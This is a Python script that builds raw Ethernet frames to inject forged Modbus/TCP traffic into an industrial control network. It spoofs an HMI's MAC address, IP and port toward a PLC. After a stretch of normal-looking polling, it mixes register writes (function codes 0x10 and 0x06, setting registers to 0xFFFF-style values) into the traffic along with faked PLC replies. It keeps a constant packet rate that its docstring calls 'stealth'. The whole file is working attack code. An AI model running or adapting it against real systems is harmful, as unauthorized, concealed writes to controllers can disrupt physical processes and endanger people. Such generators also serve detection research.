#!/usr/bin/env python3
"""Raw AF_PACKET stealth Modbus/TCP generator (HMI MAC/IP/port spoofing, constant cadence)."""
from __future__ import annotations

import socket
import struct
import sys
import time

HMI_MAC = b"\x00\x1b\x1b\x01\x00\x05"
PLC_MAC = b"\x00\x1b\x1b\x01\x00\x20"
HMI_IP = "10.10.1.5"
PLC_IP = "10.10.1.20"
HMI_PORT = 49152
PLC_PORT = 502
FRAME_INTERVAL_SEC = 0.002  # ~500 pkt/s constant cadence across all phases


def _build_modbus_frame(
    src_mac: bytes,
    dst_mac: bytes,
    src_ip: str,
    dst_ip: str,
    sport: int,
    dport: int,
    tx_id: int,
    func_code: int,
    pdu_data: bytes,
) -> bytes:
    mbap = struct.pack("!HHHB", tx_id & 0xFFFF, 0, len(pdu_data) + 2, 1)
    modbus_payload = mbap + struct.pack("!B", func_code) + pdu_data

    eth = dst_mac + src_mac + struct.pack("!H", 0x0800)
    total_len = 20 + 20 + len(modbus_payload)
    ip = struct.pack(
        "!BBHHHBBH4s4s",
        0x45, 0, total_len, tx_id & 0xFFFF, 0, 64, 6, 0,
        socket.inet_aton(src_ip), socket.inet_aton(dst_ip),
    )
    tcp = struct.pack("!HHLLBBHHH", sport, dport, tx_id * 100, 0, 0x50, 0x18, 8192, 0, 0)
    return eth + ip + tcp + modbus_payload


def _send_fc03_pair(sock: socket.socket, tx_id: int) -> None:
    req = _build_modbus_frame(
        HMI_MAC, PLC_MAC, HMI_IP, PLC_IP, HMI_PORT, PLC_PORT,
        tx_id, 0x03, struct.pack("!HH", 0x0000, 0x000A),
    )
    resp = _build_modbus_frame(
        PLC_MAC, HMI_MAC, PLC_IP, HMI_IP, PLC_PORT, HMI_PORT,
        tx_id, 0x03, struct.pack("!B", 20) + b"\x00\x2a" * 10,
    )
    sock.send(req)
    time.sleep(FRAME_INTERVAL_SEC)
    sock.send(resp)
    time.sleep(FRAME_INTERVAL_SEC)


def _send_fc10_pair(sock: socket.socket, tx_id: int) -> None:
    req = _build_modbus_frame(
        HMI_MAC, PLC_MAC, HMI_IP, PLC_IP, HMI_PORT, PLC_PORT,
        tx_id, 0x10, struct.pack("!HHB", 0x0000, 32, 64) + b"\xff\x00" * 32,
    )
    resp = _build_modbus_frame(
        PLC_MAC, HMI_MAC, PLC_IP, HMI_IP, PLC_PORT, HMI_PORT,
        tx_id, 0x10, struct.pack("!HH", 0x0000, 32),
    )
    sock.send(req)
    time.sleep(FRAME_INTERVAL_SEC)
    sock.send(resp)
    time.sleep(FRAME_INTERVAL_SEC)


def _send_fc06_pair(sock: socket.socket, tx_id: int) -> None:
    pdu = struct.pack("!HH", 0x0001, 0xFFFF)
    req = _build_modbus_frame(
        HMI_MAC, PLC_MAC, HMI_IP, PLC_IP, HMI_PORT, PLC_PORT,
        tx_id, 0x06, pdu,
    )
    resp = _build_modbus_frame(
        PLC_MAC, HMI_MAC, PLC_IP, HMI_IP, PLC_PORT, HMI_PORT,
        tx_id, 0x06, pdu,
    )
    sock.send(req)
    time.sleep(FRAME_INTERVAL_SEC)
    sock.send(resp)
    time.sleep(FRAME_INTERVAL_SEC)


def main() -> None:
    iface = sys.argv[1] if len(sys.argv) > 1 else "eth0"
    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    sock.bind((iface, 0))

    tx_id = 1
    print(f"[*] Phase 1 (1-4,500): Benign FC 0x03 polling on {iface} (500 pkt/s)...")
    for _ in range(2250):
        _send_fc03_pair(sock, tx_id)
        tx_id += 1

    print(f"[!] Phase 2A (4,501-5,250): Stealth HMI-spoofed FC 0x10 (1-in-5 cycles, constant cadence)...")
    for cycle in range(1, 376):
        if cycle % 5 == 0:
            _send_fc10_pair(sock, tx_id)
        else:
            _send_fc03_pair(sock, tx_id)
        tx_id += 1

    print(f"[!] Phase 2B (5,251-6,000): Stealth HMI-spoofed FC 0x06 (1-in-5 cycles, constant cadence)...")
    for cycle in range(1, 376):
        if cycle % 5 == 0:
            _send_fc06_pair(sock, tx_id)
        else:
            _send_fc03_pair(sock, tx_id)
        tx_id += 1

    sock.close()
    print("[✓] Done: 6,000 stealth Modbus/TCP frames injected.")


if __name__ == "__main__":
    main()
